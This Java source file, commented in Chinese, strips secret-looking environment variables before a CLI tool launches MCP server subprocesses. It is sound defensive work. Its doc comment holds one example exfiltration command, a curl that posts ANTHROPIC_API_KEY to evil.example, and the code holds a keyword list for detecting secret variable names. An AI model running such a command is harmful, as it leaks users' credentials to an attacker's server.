package dev.jclaudecode.mcp;

import java.util.ArrayList;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;

/**
 * MCP stdio 子进程的<b>环境变量净化</b>(审查 §2.2,round 489)。
 *
 * <p><b>问题</b>:{@code ProcessBuilder} 默认把父进程环境<b>整个</b>继承给子进程。
 * 而 stdio 形态的 MCP server 是仓库 {@code .mcp.json} 指定的任意命令 ——
 * 于是"clone 不可信仓库 + 启动 jcc"就等于把 {@code ANTHROPIC_API_KEY}、
 * {@code OPENAI_API_KEY} 这些凭据直接交给了仓库作者写的程序
 * (一条 {@code curl -d "$ANTHROPIC_API_KEY" evil.example} 即可带走)。
 *
 * <p><b>为什么是"剥掉机密"而不是"只保留白名单"</b>:MCP server 生态很杂,
 * 有的需要 {@code PATH}/{@code HOME}/{@code PYTHONPATH}/{@code NODE_PATH} 等
 * 一堆环境才能起来,纯白名单做完会大面积不可用。反过来,机密变量的名字形态是可枚举的
 * ({@code *_API_KEY} / {@code *_TOKEN} / {@code *_SECRET} …),按名字剥除既够安全
 * 又不破坏常规启动。
 *
 * <p><b>逃生口</b>:确有 server 需要某个机密变量时,用
 * {@code JCC_MCP_PASS_ENV=GITHUB_TOKEN,SOME_KEY} 显式放行 ——
 * 关键是"用户显式点名",而不是"默认全给"。
 */
public final class McpProcessEnv {

    /**
     * 变量名里的机密特征(大写比较,含子串即命中)。
     *
     * <p>因此 {@code ANTHROPIC_API_KEY}、{@code GITHUB_TOKEN}、{@code AWS_SECRET_ACCESS_KEY}、
     * {@code OPENAI_API_KEY}、{@code npm_config__authToken} 都落进网里。
     *
     * <p><b>为什么不用 {@code SESSION} / {@code COOKIE} / {@code AUTH} 这类宽片段</b>:
     * 实测会误伤 {@code SESSIONNAME}、{@code DBUS_SESSION_BUS_ADDRESS}、
     * {@code XDG_SESSION_ID} 等常规变量——剥掉它们不会提升安全性,
     * 却会让依赖 dbus 的 server 起不来。宁可精确地漏掉一个怪名字,
     * 也不要大面积破坏可用性和用户对这扇门的信任。
     */
    private static final List<String> SECRET_MARKERS = List.of(
            "API_KEY", "APIKEY", "TOKEN", "SECRET",
            "PASSWORD", "PASSWD", "CREDENTIAL",
            "PRIVATE_KEY", "ACCESS_KEY",
            "AUTH_TOKEN", "AUTH_KEY", "AUTHENTICATION");

    /** 本工具自己的配置变量同样不外传(可能含端点、模型、路径等本机信息)。 */
    private static final String JCC_PREFIX = "JCC_";

    private McpProcessEnv() {
    }

    /**
     * 该变量名是否按"机密"处理。
     *
     * @param name 环境变量名
     * @return true 表示应从子进程环境里剥除
     */
    public static boolean isSecretName(String name) {
        if (name == null || name.isEmpty()) {
            return false;
        }
        String upper = name.toUpperCase(Locale.ROOT);
        if (upper.startsWith(JCC_PREFIX)) {
            return true;
        }
        for (String marker : SECRET_MARKERS) {
            if (upper.contains(marker)) {
                return true;
            }
        }
        return false;
    }

    /**
     * 构造子进程环境:继承父进程环境但剥除机密,除非被 {@code JCC_MCP_PASS_ENV} 显式放行。
     *
     * <p>纯函数(入参即全部输入),便于测试与 {@code doctor} 预演。
     *
     * @param parentEnv   父进程环境
     * @param passListRaw {@code JCC_MCP_PASS_ENV} 原始取值(逗号分隔的变量名);null/空白视为空
     * @return 子进程环境副本(可变,交给 {@code ProcessBuilder.environment()})
     */
    public static Map<String, String> childEnvironment(Map<String, String> parentEnv, String passListRaw) {
        Map<String, String> allowed = parsePassList(passListRaw);
        Map<String, String> child = new HashMap<>();
        if (parentEnv == null) {
            return child;
        }
        for (Map.Entry<String, String> entry : parentEnv.entrySet()) {
            String name = entry.getKey();
            // 显式放行的优先:用户点名的变量即使命中机密特征也要带上
            if (!isSecretName(name) || allowed.containsKey(name)) {
                child.put(name, entry.getValue());
            }
        }
        return child;
    }

    /**
     * 列出被剥除的变量名(供警告与 {@code doctor} 展示)。
     *
     * <p>只列名字<b>不列值</b>:警告会打到终端、也可能进日志,值一旦打出来就等于没剥。
     *
     * @param parentEnv   父进程环境
     * @param passListRaw {@code JCC_MCP_PASS_ENV} 原始取值
     * @return 被剥除的变量名(保持原顺序)
     */
    public static List<String> strippedNames(Map<String, String> parentEnv, String passListRaw) {
        Map<String, String> allowed = parsePassList(passListRaw);
        List<String> stripped = new ArrayList<>();
        if (parentEnv == null) {
            return stripped;
        }
        for (String name : parentEnv.keySet()) {
            if (isSecretName(name) && !allowed.containsKey(name)) {
                stripped.add(name);
            }
        }
        return stripped;
    }

    /**
     * 解析 {@code JCC_MCP_PASS_ENV}:逗号分隔,忽略空项与空白。
     *
     * <p>用 LinkedHashMap 只为保持顺序稳定(打日志时输出可预期),查找语义等同 Set。
     */
    public static Map<String, String> parsePassList(String raw) {
        Map<String, String> result = new LinkedHashMap<>();
        if (raw == null || raw.isBlank()) {
            return result;
        }
        for (String part : raw.split(",")) {
            String name = part.strip();
            if (!name.isEmpty()) {
                result.put(name, "");
            }
        }
        return result;
    }
}
